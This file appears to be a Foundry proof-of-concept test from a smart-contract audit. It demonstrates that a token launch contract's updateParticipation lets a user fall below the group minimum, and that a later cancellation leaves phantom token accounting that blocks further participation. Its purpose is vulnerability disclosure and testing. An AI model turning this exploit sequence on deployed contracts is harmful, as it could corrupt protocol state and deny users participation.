// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_184_L11_r2 is ExhibitHarness {
    bytes32 constant NEW_PART_ID = keccak256("newPart");

    function exploit() internal override {
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _setupLaunchGroup();
        _configureGroup();
        _participate();
        _updateBelowMin();
        _cancelLeavesPhantomTokens();
    }

    function _configureGroup() private {
        vm.startPrank(manager);
        // price 0.5 currency per token so currency deltas != token deltas
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.minTokenAmountPerUser = 100 * 10 ** launch.tokenDecimals();
        launch.setLaunchGroupSettings(testLaunchGroupId, settings);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateBelowMin() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_PART_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 50 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user1);
        launch.updateParticipation(req, sig);

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PART_ID);
        uint256 min = launch.getLaunchGroupSettings(testLaunchGroupId).minTokenAmountPerUser;
        assertLt(info.tokenAmount, min, "token amount below min: invariant broken by updateParticipation");
        _impact("broken_invariant", min - info.tokenAmount);
    }

    function _cancelLeavesPhantomTokens() private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: NEW_PART_ID,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user1);
        launch.cancelParticipation(req, sig);

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PART_ID);
        assertEq(info.tokenAmount, 0, "participation zeroed");
        assertEq(info.currencyAmount, 0, "currency zeroed");

        // After full cancellation the user holds no participation at all, yet the
        // protocol still records 475e18 tokens for this userId: the corrupted
        // (currency-based) accounting from updateParticipation persists through
        // cancellation and permanently breaks the per-user token invariant.
        uint256 phantom = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        assertGt(phantom, 0, "phantom userTokens remain after cancel: invariant broken");
        _impact("broken_invariant", phantom);

        // The phantom entry also blocks the user from ever participating again
        // in this group (MaxUserParticipationsReached), a lasting corrupted state.
        assertTrue(
            launch.getNumUniqueParticipantsByLaunchGroup(testLaunchGroupId) > 0,
            "user still counted as participant with zero participations"
        );
    }
}
